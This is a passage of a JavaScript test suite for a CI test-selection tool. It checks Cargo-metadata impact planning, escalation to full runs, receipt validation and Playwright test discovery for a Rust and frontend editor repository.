  assert.ok(!res.stdout.includes("proof-ok"), "import must not execute proofs");
  assert.ok(!(res.stderr ?? "").includes("node-proofs:"), "import must not report a run");
});

test("TASK-679/TASK-695 concurrency resolution: default 1, explicit/env 1|2, rest invalid", () => {
  const prev = process.env.NODE_PROOFS_CONCURRENCY;
  delete process.env.NODE_PROOFS_CONCURRENCY;
  try {
    assert.equal(DEFAULT_CONCURRENCY, 1);
    assert.equal(resolveConcurrency(undefined), 1, "default stays sequential");
    assert.equal(resolveConcurrency(1), 1);
    assert.equal(resolveConcurrency(2), 2);
    assert.equal(resolveConcurrency("2"), 2);
    process.env.NODE_PROOFS_CONCURRENCY = "2";
    assert.equal(resolveConcurrency(undefined), 2, "env beats default");
    assert.equal(resolveConcurrency(1), 1, "explicit beats env");
    for (const bad of [0, 3, "9", "x"]) assert.equal(resolveConcurrency(bad), null, String(bad));
  } finally {
    if (prev === undefined) delete process.env.NODE_PROOFS_CONCURRENCY;
    else process.env.NODE_PROOFS_CONCURRENCY = prev;
  }
});

test("TASK-403 inventory wires node proofs via the runner profile invoked by a pipeline", (t) => {
  const root = makeFixture(t);
  for (const rel of [
    "frontend/src/services/webmcp-adapter.test.ts",
    "frontend/src/hooks/useDockPrefs.migration.test.ts",
    "frontend/src/services/orphan-proof.test.ts",
  ]) {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, "// proof\n");
  }
  const allThree = [
    "frontend/src/hooks/useDockPrefs.migration.test.ts",
    "frontend/src/services/orphan-proof.test.ts",
    "frontend/src/services/webmcp-adapter.test.ts",
  ];
  assert.deepEqual(inventory(root).nodeTests.orphans, allThree, "no runner invocation in any fixture pipeline: all orphan");
  writeFileSync(
    join(root, "pipelines/ci/quick.pipeline.kts"),
    'sh("node tools/pipeline-inventory/node-proofs.mjs --profile quick")\n',
  );
  assert.deepEqual(
    inventory(root).nodeTests.orphans,
    ["frontend/src/services/orphan-proof.test.ts"],
    "quick profile wires exactly its pinned proofs; the unlisted one stays orphan",
  );
});

test("TASK-399 crate src change selects dependent compile witnesses from Cargo.toml path deps", () => {
  const plan = planSelection(REPO, ["crates/editor-protocol/src/lib.rs"]);
  assert.equal(plan.mode, "focal");
  const commands = plan.steps.map((s) => s.command);
  // Direct path-dependents of editor-protocol (cargo metadata evidence):
  // editor-application, editor-bevy, editor-wasm must still compile/pass
  // their lib tests against the changed crate.
  for (const dep of ["editor-application", "editor-bevy", "editor-wasm"]) {
    assert.ok(commands.some((c) => c.includes(`-p ${dep} --lib`)), `dependent witness: ${dep} --lib`);
  }
});

test("TASK-399 uncertain changes escalate to full and never leak focal steps", () => {
  const cases = [
    ["crates/editor-model/build.rs"],
    ["crates/editor-model/benches/bench.rs"],
    ["frontend/package.json"],
    ["frontend/playwright.domain.config.ts"],
    ["scripts/opensandbox-provider-tests.sh"],
    ["crates/editor-model/src/rig.rs", "crates/editor-bevy/src/lib.rs", "crates/editor-protocol/src/lib.rs"],
    ["crates/editor-model/src/rig.rs", "mystery/path.rs"],
  ];
  for (const files of cases) {
    const plan = planSelection(REPO, files);
    assert.equal(plan.mode, "full", JSON.stringify(files));
    assert.ok(plan.steps.some((s) => s.command.includes("--workspace --all-targets")), JSON.stringify(files));
    assert.ok(
      !plan.steps.some((s) => s.level !== "FULL" && s.level !== "L0"),
      `no focal step leaks on escalation: ${JSON.stringify(files)}`,
    );
  }
});

test("TASK-399 receipt validity is reported and never omits a step", (t) => {
  const root = makeFixture(t);
  mkdirSync(join(root, "crates/editor-application/tests"), { recursive: true });
  writeFileSync(join(root, "crates/editor-application/tests/gallery_corpus.rs"), "// corpus\n");
  mkdirSync(join(root, "gallery"), { recursive: true });
  writeFileSync(join(root, "gallery/demo.gallery.json"), "{}\n");
  const files = ["gallery/demo.gallery.json"];
  const commandsOf = (plan) => plan.steps.map((s) => s.command);
  // TASK-425: the corpus target must be declared in cargo metadata
  // (injected here); a .rs file on disk alone no longer proves it.
  const galleryMeta = fakeMetadata([{ name: "editor-application", testTargets: ["gallery_corpus"] }]);
  const base = commandsOf(planSelection(root, files, { metadataLoader: () => galleryMeta }));
  assert.equal(planSelection(root, files).receipt.status, "not_checked");

  const receiptDir = join(root, "target/pipeline-receipts");
  mkdirSync(receiptDir, { recursive: true });
  const receiptPath = join(receiptDir, "quick.json");
  const quickChecks = ["inventory", "pipelines-validate", "frontend-node-tests", "editor-model-lib"];
  const writeReceipt = (v) => writeFileSync(receiptPath, typeof v === "string" ? v : JSON.stringify(v));
  const opts = { head: "h1", treeKey: "t1", metadataLoader: () => galleryMeta };

  // TASK-694: a valid receipt must carry complete run identity.
  const quickRun = {
    runId: "run-fixture", source: "pipelines/ci/quick.pipeline.kts", profile: "quick",
    headStart: "h1", headEnd: "h1", treeKeyStart: "t1", treeKeyEnd: "t1",
    startedAt: "2026-01-01T00:00:00Z", endedAt: "2026-01-01T00:01:00Z",
    targetDir: "/tmp/target", tool: { git: "git version fixture", node: "v-fixture" },
  };
  writeReceipt({ head: "h1", treeKey: "t1", source: "pipelines/ci/quick.pipeline.kts", checks: quickChecks, run: quickRun });
  let plan = planSelection(root, files, opts);
  assert.equal(plan.receipt.status, "valid");
  assert.deepEqual(commandsOf(plan), base, "a valid receipt removes no step; gates stay intact");

  writeReceipt({ head: "h1", treeKey: "OTHER", source: "pipelines/ci/quick.pipeline.kts", checks: quickChecks });
  plan = planSelection(root, files, opts);
  assert.equal(plan.receipt.status, "stale");
  assert.deepEqual(commandsOf(plan), base);

  writeReceipt({ head: "h1", treeKey: "t1", source: "pipelines/ci/quick.pipeline.kts", checks: ["inventory"], run: quickRun });
  plan = planSelection(root, files, opts);
  assert.equal(plan.receipt.status, "incomplete");
  assert.deepEqual(commandsOf(plan), base);

  writeReceipt("this is not json");
  plan = planSelection(root, files, opts);
  assert.equal(plan.receipt.status, "unparseable");
  assert.deepEqual(commandsOf(plan), base);

  rmSync(receiptPath);
  plan = planSelection(root, files, opts);
  assert.equal(plan.receipt.status, "absent");
  assert.deepEqual(commandsOf(plan), base);
});

// TASK-395: the heavy-target pilot cohort names only real
// editor-bevy test targets, one --test flag each (process isolation
// preserved), and builds the exact bld command used for the
// before/after measurement recorded in docs/testing/pyramid.md.
test("TASK-395 rust cohort pilot targets exist and form one command", () => {
  assert.equal(RUST_COHORT_PILOT.crate, "editor-bevy");
  assert.equal(RUST_COHORT_PILOT.targets.length, 6);
  for (const t of RUST_COHORT_PILOT.targets) {
    assert.ok(
      existsSync(join(REPO, "crates/editor-bevy/tests", `${t}.rs`)),
      `cohort target on disk: crates/editor-bevy/tests/${t}.rs`,
    );
  }
  const cmd = cohortCommand();
  assert.match(cmd, /^bld rust cargo test -p editor-bevy /);
  for (const t of RUST_COHORT_PILOT.targets) assert.ok(cmd.includes(`--test ${t}`), `--test ${t}`);
  assert.ok(cmd.endsWith("--locked"), "cohort command stays --locked");
  assert.ok(cohortCommand({ buildOnly: true }).endsWith("--locked --no-run"));
});

// TASK-404: transitive impact from cargo metadata + feature/gallery/
// capability/GUI witnesses. Synthetic workspaces are injected through
// metadataLoader so the model is proven without depending on the real
// Cargo graph; the real-repo cases below prove the wiring against the
// live metadata. Every uncertainty must escalate to full with no focal
// step leaking (fallback plans carry only FULL + L0 inventory steps).
function fakeMetadata(packages) {
  return {
    workspace_members: packages.map((p) => `path+file:///fixture/crates/${p.name}#0.1.0`),
    packages: packages.map((p) => ({
      id: `path+file:///fixture/crates/${p.name}#0.1.0`,
      name: p.name,
      version: "0.1.0",
      manifest_path: `/fixture/crates/${p.name}/Cargo.toml`,
      features: p.features ?? {},
      dependencies: (p.deps ?? []).map((d) => ({
        name: d.name,
        path: d.path ?? `/fixture/crates/${d.name}`,
        features: d.features ?? [],
        uses_default_features: d.usesDefault ?? true,
        kind: d.kind ?? null,
      })),
      targets: [
        { name: p.name.replace(/-/g, "_"), kind: ["lib"] },
        ...(p.testTargets ?? []).map((name) => ({
          name,
          kind: ["test"],
          src_path: `/fixture/crates/${p.name}/tests/${name}.rs`,
        })),
      ],
    })),
  };
}

function makeImpactFixture(t, files) {
  const root = mkdtempSync(join(tmpdir(), "task404-impact-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  for (const [rel, content] of Object.entries(files)) {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
  }
  return root;
}

function assertNoFocalLeak(plan) {
  assert.equal(plan.mode, "full");
  assert.ok(plan.steps.some((s) => s.command.includes("--workspace --all-targets")), "full battery selected");
  assert.ok(
    plan.steps.every((s) => s.level === "FULL" || s.level === "L0"),
    `no focal step leaks on escalation: ${plan.steps.map((s) => s.level).join(",")}`,
  );
}

test("TASK-404 transitive-only dependent gets a compile witness at its BFS distance", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": "pub fn x() {}\n",
    "crates/mid/src/lib.rs": "",
    "crates/top/src/lib.rs": "",
  });
  const meta = fakeMetadata([
    { name: "demo" },
    { name: "mid", deps: [{ name: "demo" }] },
    { name: "top", deps: [{ name: "mid" }] },
  ]);
  const plan = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => meta });
  assert.equal(plan.mode, "focal");
  const commands = plan.steps.map((s) => s.command);
  assert.ok(commands.some((c) => c.includes("-p mid --lib")), "direct dependent witnessed");
  assert.ok(commands.some((c) => c.includes("-p top --lib")), "transitive-only dependent witnessed");
  assert.deepEqual(plan.impact.crates.demo.transitiveDependents, [
    { crate: "mid", distance: 1 },
    { crate: "top", distance: 2 },
  ]);
});

test("TASK-404 unavailable or malformed cargo metadata escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, { "crates/demo/src/lib.rs": "pub fn x() {}\n" });
  const throwing = planSelection(root, ["crates/demo/src/lib.rs"], {
    metadataLoader: () => { throw new Error("cargo missing"); },
  });
  assertNoFocalLeak(throwing);
  assert.match(throwing.reason, /cargo metadata unavailable/);
  const malformed = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => ({}) });
  assertNoFocalLeak(malformed);
  assert.match(malformed.reason, /transitive impact model unavailable/);
});

test("TASK-404 path dependency outside the workspace escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": "pub fn x() {}\n",
    "crates/mid/src/lib.rs": "",
  });
  const meta = fakeMetadata([
    { name: "demo" },
    { name: "mid", deps: [{ name: "demo", path: "/fixture/elsewhere/demo" }] },
  ]);
  const plan = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => meta });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /not a workspace crate/);
});

test("TASK-404 undeclared cfg feature in changed src escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": '#[cfg(feature = "ghost")] pub fn x() {}\n',
  });
  const meta = fakeMetadata([{ name: "demo" }]);
  const plan = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => meta });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /unresolved feature\(s\) ghost/);
});

test("TASK-404 dangling default-feature expansion escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": '#[cfg(feature = "default")] pub fn x() {}\n',
  });
  const meta = fakeMetadata([{ name: "demo", features: { default: ["ghostfeat"] } }]);
  const plan = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => meta });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /unresolved feature expansion/);
});

test("TASK-404 feature-gated change with transitive-only dependents escalates without leaks", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": '#[cfg(feature = "f")] pub fn x() {}\n',
    "crates/mid/src/lib.rs": "",
    "crates/top/src/lib.rs": "",
  });
  const meta = fakeMetadata([
    { name: "demo", features: { f: [], default: ["f"] } },
    { name: "mid", deps: [{ name: "demo" }] },
    { name: "top", deps: [{ name: "mid" }] },
  ]);
  const plan = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => meta });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /transitive-only dependent\(s\) top/);
});

test("TASK-404 default-disabled dependent gets a namespaced feature witness; cross-enabled dependent does not", (t) => {
  const root = makeImpactFixture(t, {
    "crates/runtime/src/lib.rs": '#[cfg(feature = "bevy2d")] pub fn x() {}\n',
    "crates/cohort/src/lib.rs": "",
    "crates/app/src/lib.rs": "",
  });
  const meta = fakeMetadata([
    { name: "runtime", features: { bevy2d: [], default: ["bevy2d"] } },
    { name: "cohort", deps: [{ name: "runtime", usesDefault: false }] },
    {
      name: "app",
      features: { default: ["playtest"], playtest: ["runtime/bevy2d"] },
      deps: [{ name: "runtime", usesDefault: false }],
    },
  ]);
  const plan = planSelection(root, ["crates/runtime/src/lib.rs"], { metadataLoader: () => meta });
  assert.equal(plan.mode, "focal");
  const commands = plan.steps.map((s) => s.command);
  assert.ok(
    commands.some((c) => c.includes("-p cohort --lib --features runtime/bevy2d")),
    "cohort builds runtime without its default feature: namespaced witness selected",
  );
  assert.ok(
    !commands.some((c) => c.includes("-p app --lib --features")),
    "app default re-enables runtime/bevy2d cross-crate: plain --lib witness suffices",
  );
  assert.deepEqual(plan.impact.crates.runtime.cfgFeatures, ["bevy2d"]);
  assert.deepEqual(plan.impact.crates.runtime.relevantFeatures, ["bevy2d"]);
  assert.equal(plan.impact.crates.runtime.featureWitnesses.length, 1);
});

test("TASK-404 relevant feature outside default gets an own-crate feature witness", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": '#[cfg(feature = "extra")] pub fn x() {}\n',
  });
  const meta = fakeMetadata([{ name: "demo", features: { extra: [], default: [] } }]);
  const plan = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => meta });
  assert.equal(plan.mode, "focal");
  assert.ok(plan.steps.some((s) => s.command.includes("-p demo --lib --features extra")), "own --features witness");
  assert.deepEqual(plan.impact.crates.demo.relevantFeatures, ["extra"]);
});

test("TASK-404 protocol change selects capability and Gallery witnesses on the real repo", () => {
  const plan = planSelection(REPO, ["crates/editor-protocol/src/lib.rs"]);
  assert.equal(plan.mode, "focal");
  const commands = plan.steps.map((s) => s.command);
  assert.ok(
    commands.some((c) => c.includes("-p editor-application --test scene_cli") && c.includes("capabilities_command_serves_task171_inventory")),
    "served capability inventory witnessed cross-crate (single filtered test)",
  );
  assert.ok(commands.some((c) => c.includes("--test capability_inventory")), "capability inventory target");
  assert.ok(commands.some((c) => c.includes("--test gallery_corpus")), "Gallery corpus witness");
  assert.ok(
    commands.some((c) => c.includes("-p editor-semantic-cohort --lib")),
    "transitive-only dependent (distance 2 via editor-application) witnessed",
  );
  assert.ok(plan.impact.capabilityWitnesses.length >= 2, "capability witnesses recorded in impact");
  assert.equal(plan.impact.galleryWitnesses.length, 1);
});

test("TASK-404 gameplay-runtime change selects the Gallery corpus witness on the real repo", () => {
  const plan = planSelection(REPO, ["crates/gameplay-runtime/src/runtime.rs"]);
  assert.equal(plan.mode, "focal");
  assert.ok(plan.steps.some((s) => s.command.includes("--test gallery_corpus")), "gallery corpus witness for runtime change");
  assert.ok(
    plan.steps.some((s) => s.command.includes("-p editor-semantic-cohort --lib --features gameplay-runtime/bevy2d")),
    "feature witness for the default-disabled dependent",
  );
});

test("TASK-404 missing capability witness target escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, {
    "crates/editor-protocol/src/lib.rs": "pub fn x() {}\n",
    "crates/editor-protocol/tests/capability_inventory.rs": "",
    "crates/editor-protocol/tests/capability_passport.rs": "",
    "crates/editor-application/tests/gallery_corpus.rs": "",
  });
  // TASK-425: witness existence is metadata membership, not a .rs
  // file on disk — protocol declares both own witnesses, the
  // cross-crate scene_cli witness is undeclared.
  const meta = fakeMetadata([
    { name: "editor-protocol", testTargets: ["capability_inventory", "capability_passport"] },
    { name: "editor-application", testTargets: ["gallery_corpus"] },
  ]);
  const plan = planSelection(root, ["crates/editor-protocol/src/lib.rs"], { metadataLoader: () => meta });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /capability witness target editor-application:scene_cli not declared in cargo metadata/);
});

// TASK-501: logic tests inject the lister (hermetic, no subprocess);
// real --list discovery is proven by the skip-guarded real tests.
const guiLister501 = () => ({ status: 0, stdout: listJson([["chromium", "capabilities-smoke.spec.ts"]]), stderr: "" });

test("TASK-404 rendered UI change selects the existing GUI functional witness; plain .ts does not", () => {
  const gui = planSelection(REPO, ["frontend/src/App.tsx"], { listChecker: guiLister501 });
  assert.equal(gui.mode, "focal");
  assert.ok(
    gui.steps.some(
      (s) =>
        s.level === "L3" &&
        s.command.includes("playwright test") &&
        s.command.includes("--config=playwright.smoke.config.ts") &&
        s.command.includes("tests/capabilities-smoke.spec.ts"),
    ),
    "capabilities-smoke functional witness under the smoke config",
  );
  assert.equal(gui.impact.guiWitnesses.length, 1);
  const plain = planSelection(REPO, ["frontend/src/services/webmcp-adapter.test.ts"]);
  assert.equal(plain.mode, "focal");
  assert.ok(!plain.steps.some((s) => s.command.includes("playwright test")), "headless .ts proof needs no browser witness");
});

test("TASK-404 GUI change without the functional witness spec escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, { "frontend/src/App.tsx": "export default () => null;\n" });
  const plan = planSelection(root, ["frontend/src/App.tsx"]);
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /capabilities-smoke\.spec\.ts is missing/);
});

test("TASK-404 a valid receipt is informational on a transitive plan and removes no step", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": "pub fn x() {}\n",
    "crates/mid/src/lib.rs": "",
    "crates/top/src/lib.rs": "",
  });
  const meta = fakeMetadata([
    { name: "demo" },
    { name: "mid", deps: [{ name: "demo" }] },
    { name: "top", deps: [{ name: "mid" }] },
  ]);
  const receiptDir = join(root, "target/pipeline-receipts");
  mkdirSync(receiptDir, { recursive: true });
  writeFileSync(
    join(receiptDir, "quick.json"),
    JSON.stringify({
      head: "h1",
      treeKey: "t1",
      source: "pipelines/ci/quick.pipeline.kts",
      checks: ["inventory", "pipelines-validate", "frontend-node-tests", "editor-model-lib"],
      // TASK-694: complete run identity for a valid receipt fixture.
      run: {
        runId: "run-fixture", source: "pipelines/ci/quick.pipeline.kts", profile: "quick",
        headStart: "h1", headEnd: "h1", treeKeyStart: "t1", treeKeyEnd: "t1",
        startedAt: "2026-01-01T00:00:00Z", endedAt: "2026-01-01T00:01:00Z",
        targetDir: "/tmp/target", tool: { git: "git version fixture", node: "v-fixture" },
      },
    }),
  );
  const files = ["crates/demo/src/lib.rs"];
  const base = planSelection(root, files, { metadataLoader: () => meta });
  const withReceipt = planSelection(root, files, { metadataLoader: () => meta, head: "h1", treeKey: "t1" });
  assert.equal(withReceipt.receipt.status, "valid");
  assert.deepEqual(
    withReceipt.steps.map((s) => s.command),
    base.steps.map((s) => s.command),
    "a valid receipt removes no step; mandatory gates stay intact",
  );
  assert.ok(withReceipt.steps.some((s) => s.command.includes("-p top --lib")), "transitive witness intact");
});

// TASK-425: cargo metadata is the single source for test targets,
// features and dependencies. The textual reverseDependents and the
// .rs-filename crateTestTargets had no consumer outside selection.mjs
// (repo-wide census at implementation time), so both exports are
// retired; anything metadata does not declare escalates to full.
test("TASK-425 textual reverseDependents and filename crateTestTargets exports are retired", () => {
  assert.equal(selectionModule.reverseDependents, undefined);
  assert.equal(selectionModule.crateTestTargets, undefined);
  assert.equal(typeof selectionModule.metadataTestTargets, "function");
  assert.equal(typeof selectionModule.buildImpactGraph, "function");
});

test("TASK-425 src change selects exactly the metadata-declared test targets", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": "pub fn x() {}\n",
    "crates/demo/tests/declared.rs": "",
    "crates/demo/tests/ondisk_only.rs": "",
  });
  const meta = fakeMetadata([{ name: "demo", testTargets: ["declared", "metadata_only"] }]);
  const plan = planSelection(root, ["crates/demo/src/lib.rs"], { metadataLoader: () => meta });
  assert.equal(plan.mode, "focal");
  const commands = plan.steps.map((s) => s.command);
  assert.ok(commands.some((c) => c.includes("-p demo --test declared")), "declared in metadata and on disk");
  assert.ok(commands.some((c) => c.includes("-p demo --test metadata_only")), "declared in metadata wins without a file on disk");
  assert.ok(!commands.some((c) => c.includes("ondisk_only")), "undeclared .rs on disk is never selected");
});

test("TASK-425 changed test file not declared in cargo metadata escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, {
    "crates/demo/src/lib.rs": "",
    "crates/demo/tests/ghost.rs": "",
    "crates/demo/tests/support/mod.rs": "",
  });
  const meta = fakeMetadata([{ name: "demo", testTargets: ["declared"] }]);
  const ghost = planSelection(root, ["crates/demo/tests/ghost.rs"], { metadataLoader: () => meta });
  assertNoFocalLeak(ghost);
  assert.match(ghost.reason, /changed test target demo:ghost is not declared in cargo metadata/);
  const noTargets = planSelection(root, ["crates/demo/tests/support/mod.rs"], {
    metadataLoader: () => fakeMetadata([{ name: "demo", testTargets: [] }]),
  });
  assertNoFocalLeak(noTargets);
  assert.match(noTargets.reason, /declares no test targets in cargo metadata/);
});

// TASK-466 (AC1/AC2): the Add Component route is closed tabularly —
// button, handler, verifier/controller, gateway, the exact Rust
// nodes, the course adapter/config and both sister specs each
// select their focal lane exactly once; unrelated changes select
// none; a missing required witness escalates explicitly to full.
const COURSE_COMMAND_466 =
  "cd frontend && npx playwright test --config=playwright.task447.config.ts tests/task447-course-add-component.spec.ts";
const TASK442_COMMAND_466 =
  "cd frontend && npx playwright test --config=playwright.task442.config.ts tests/task442-wasm-availability.spec.ts";

// TASK-501: the course and TASK-442 pairs are --list-verified like
// every focal lane; inject discovery so this logic test stays
// hermetic (real discovery is covered by skip-guarded real tests).
const courseLister501 = () => ({
  status: 0,
  stdout: listJson([
    ["task447", "task447-course-add-component.spec.ts"],
    ["task442", "task442-wasm-availability.spec.ts"],
    // AddComponentButton.tsx is also a rendered-UI (.tsx) witness
    // trigger: TASK-501 verifies the smoke pair on the same plan.
    ["chromium", "capabilities-smoke.spec.ts"],
  ]),
  stderr: "",
});

test("TASK-466 every Add Component route node selects the course regression exactly once", () => {
  const routeFiles = [
    "frontend/src/components/AddComponentButton.tsx",
    "frontend/src/hooks/useSceneHandlers.ts",
    "frontend/src/hooks/scene-state-controller.ts",
    "frontend/src/services/EditorGateway.ts",
    "crates/editor-model/src/command.rs",
    "crates/editor-application/src/authoring.rs",
    "crates/editor-bevy/src/processor.rs",
    "crates/editor-bevy/src/lib.rs",
    "frontend/tests/course/add-component.ts",
    "frontend/playwright.task447.config.ts",
    "frontend/tests/task447-course-add-component.spec.ts",
  ];
  for (const f of routeFiles) {
    const plan = planSelection(REPO, [f], { listChecker: courseLister501 });
    assert.equal(plan.mode, "focal", f);
    const hits = plan.steps.filter((s) => s.command === COURSE_COMMAND_466);
    assert.equal(hits.length, 1, `course lane once for ${f}`);
    assert.ok(
      plan.steps.some((s) => s.command === "node tools/pipeline-inventory/inventory.mjs"),
      `inventory control retained for ${f}`,
    );
  }
  // All frontend route nodes together: still exactly one selection.
  const combined = planSelection(REPO, routeFiles.slice(0, 4), { listChecker: courseLister501 });
  assert.equal(combined.steps.filter((s) => s.command === COURSE_COMMAND_466).length, 1);
  // Sister spec TASK-442 keeps its dedicated-config lane (no generic lane).
  const plan442 = planSelection(REPO, ["frontend/tests/task442-wasm-availability.spec.ts"], { listChecker: courseLister501 });
  assert.equal(plan442.steps.filter((s) => s.command === TASK442_COMMAND_466).length, 1);
  assert.ok(!plan442.steps.some((s) => s.command === COURSE_COMMAND_466));
});

test("TASK-466 unrelated changes select no course regression", () => {
  const unrelated = [
    "frontend/src/services/webmcp-adapter.ts",
    "frontend/src/components/SchemaAuthoringPanel.tsx",
    "crates/editor-model/src/rig.rs",
  ];
  for (const f of unrelated) {
    const plan = planSelection(REPO, [f], { listChecker: guiLister501 });
    assert.ok(!plan.steps.some((s) => s.command.includes("task447")), `no course lane for ${f}`);
  }
});

test("TASK-466 missing course witness escalates to full without focal leaks", (t) => {
  const root = makeFixture(t);
  const plan = planSelection(root, ["frontend/src/hooks/useSceneHandlers.ts"]);
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /course regression \(TASK-447\) required by frontend\/src\/hooks\/useSceneHandlers\.ts but missing on disk/);
});

test("TASK-425 curated dependent witness undeclared in metadata escalates to full without leaks", (t) => {
  const root = makeImpactFixture(t, { "crates/editor-model/src/lib.rs": "pub fn x() {}\n" });
  // gallery_corpus is declared so the Gallery check passes and the
  // curated rig_parity dependent witness is the failing gate.
  const meta = fakeMetadata([
    { name: "editor-model" },
    { name: "editor-application", testTargets: ["gallery_corpus"] },
    { name: "editor-bevy" },
  ]);
  const plan = planSelection(root, ["crates/editor-model/src/lib.rs"], { metadataLoader: () => meta });
  assertNoFocalLeak(plan);
  assert.match(plan.reason, /dependent witness target editor-application:rig_parity not declared in cargo metadata/);
});

// TASK-478 (R9-J): static declaration vs real Playwright discovery.
// The fake lister returns canned --reporter=json payloads shaped
// exactly like the real one (suites[].specs[].tests[].projectName);
// the end-to-end real-lister test below covers the subprocess path.
function listJson(pairs) {
  const suites = pairs.map(([projectName, file], i) => ({
    title: file,
    file,
    specs: [{ title: `t${i}`, file, tests: [{ projectName }] }],
  }));
  return JSON.stringify({ suites, errors: [], stats: { skipped: pairs.length } });
}

test("TASK-478 parseListJson reduces nested suites to (project, file) counts", () => {
  const text = JSON.stringify({
    suites: [
      {
        title: "task443-boot-menus.spec.ts",
        file: "task443-boot-menus.spec.ts",
        specs: [],
        suites: [
          {
            title: "boot",
            file: "task443-boot-menus.spec.ts",
            specs: [
              { title: "a", file: "task443-boot-menus.spec.ts", tests: [{ projectName: "chromium" }, { projectName: "chromium" }] },
              { title: "b", file: "task443-boot-menus.spec.ts", tests: [{ projectName: "dedicated" }] },
            ],
          },
        ],
      },
    ],
    errors: [],
  });
  const { pairs } = parseListJson(text);
  assert.equal(pairs.get("chromium::task443-boot-menus.spec.ts"), 2);
  assert.equal(pairs.get("dedicated::task443-boot-menus.spec.ts"), 1);
});

// TASK-503: a spec logging at collection time (task484's
// TASK484[artifact] line, TASK-502) must not break the --list
// contrast: leading stdout noise is skipped, the JSON report wins,
// and output with no parseable report still fails loudly.
test("TASK-503 parseListJson skips collection-time stdout noise before the report", () => {
  const noisy =
    'TASK484[artifact] {"present":true,"path":"src/wasm/editor_application_bg.wasm"}\n' +
    JSON.stringify({ suites: [{ specs: [{ file: "task484-undo-redo-real.spec.ts", tests: [{ projectName: "chromium" }] }] }], errors: [] }, null, 2);
  const { pairs } = parseListJson(noisy);
  assert.equal(pairs.get("chromium::task484-undo-redo-real.spec.ts"), 1);
  assert.throws(() => parseListJson("not json at all\n{broken\n"));
});

function makeDiscoveryFixture(t, { declared, specText }) {
  const root = mkdtempSync(join(tmpdir(), "discovery-test-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const write = (rel, content) => {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
  };
  write(
    "frontend/playwright.domain.config.ts",
    `export default { projects: [{ name: "chromium", grep: /@domain/, testMatch: [${declared.map((f) => `"${f}"`).join(", ")}] }] };\n`,
  );
  write("frontend/tests/task443-boot-menus.spec.ts", specText);
  write("pipelines/ci/full.pipeline.kts", 'sh("npx playwright test --config=playwright.domain.config.ts")\n');
  write("pipelines/ci/quick.pipeline.kts", 'sh("true")\n');
  write("pipelines/gates/contracts.pipeline.kts", 'sh("true")\n');
  write("pipelines/maintenance/performance.pipeline.kts", 'sh("true")\n');
  return root;
}

const TASK443_TAGGED = '// @domain in a header comment\ntest.describe("boot", { tag: ["@domain"] }, () => {});\n';
const TASK443_COMMENT_ONLY = '// @domain in a header comment\ntest.describe("boot", { tag: [] }, () => {});\n';

test("TASK-478 contrast: declared and discovered agree (control)", (t) => {
  const root = makeDiscoveryFixture(t, { declared: ["task443-boot-menus.spec.ts"], specText: TASK443_TAGGED });
  const { results, ok } = runContrast(root, ["playwright.domain.config.ts"], () => ({
    status: 0,
    stdout: listJson([["chromium", "task443-boot-menus.spec.ts"]]),
    stderr: "",
  }));
  assert.equal(ok, true);
  assert.equal(results[0].state, "discovered");
  assert.equal(results[0].tests, 1);
});

test("TASK-478 contrast: tag retired to a comment only discovers zero tests", (t) => {
  const root = makeDiscoveryFixture(t, { declared: ["task443-boot-menus.spec.ts"], specText: TASK443_COMMENT_ONLY });
  assert.equal(specTags(TASK443_COMMENT_ONLY).has("domain"), false, "comment-only @domain no longer counts statically");
  assert.equal(specCoverage(root).coveredBy.has("task443-boot-menus.spec.ts"), false, "grep filter drops it statically too");
  // Real Playwright under grep /@domain/ discovers nothing for the file:
  const { results, ok } = runContrast(root, ["playwright.domain.config.ts"], () => ({ status: 0, stdout: listJson([]), stderr: "" }));
  assert.equal(ok, false);
  assert.deepEqual(results[0].zeroTests, ["chromium::task443-boot-menus.spec.ts"]);
});

test("TASK-478 contrast: removal from the project is intent-missing, not silent coverage", (t) => {
  const root = makeDiscoveryFixture(t, { declared: [], specText: TASK443_TAGGED });
  const { results, ok } = runContrast(root, ["playwright.domain.config.ts"], () => ({ status: 0, stdout: listJson([]), stderr: "" }));
  assert.equal(ok, false, "the R10 false-green (still covered) must not recur");
  assert.equal(results[0].intentMissing.length, 1);
  assert.match(results[0].intentMissing[0], /^task443-boot-menus\.spec\.ts /);
  assert.deepEqual(results[0].zeroTests, [], "nothing declared, so pair equality alone would have passed");
});

test("TASK-478 contrast: list-error and unexpected discovery are distinct states", (t) => {
  const root = makeDiscoveryFixture(t, { declared: ["task443-boot-menus.spec.ts"], specText: TASK443_TAGGED });
  const failed = runContrast(root, ["playwright.domain.config.ts"], () => ({ status: 1, stdout: "", stderr: "config boom" }));
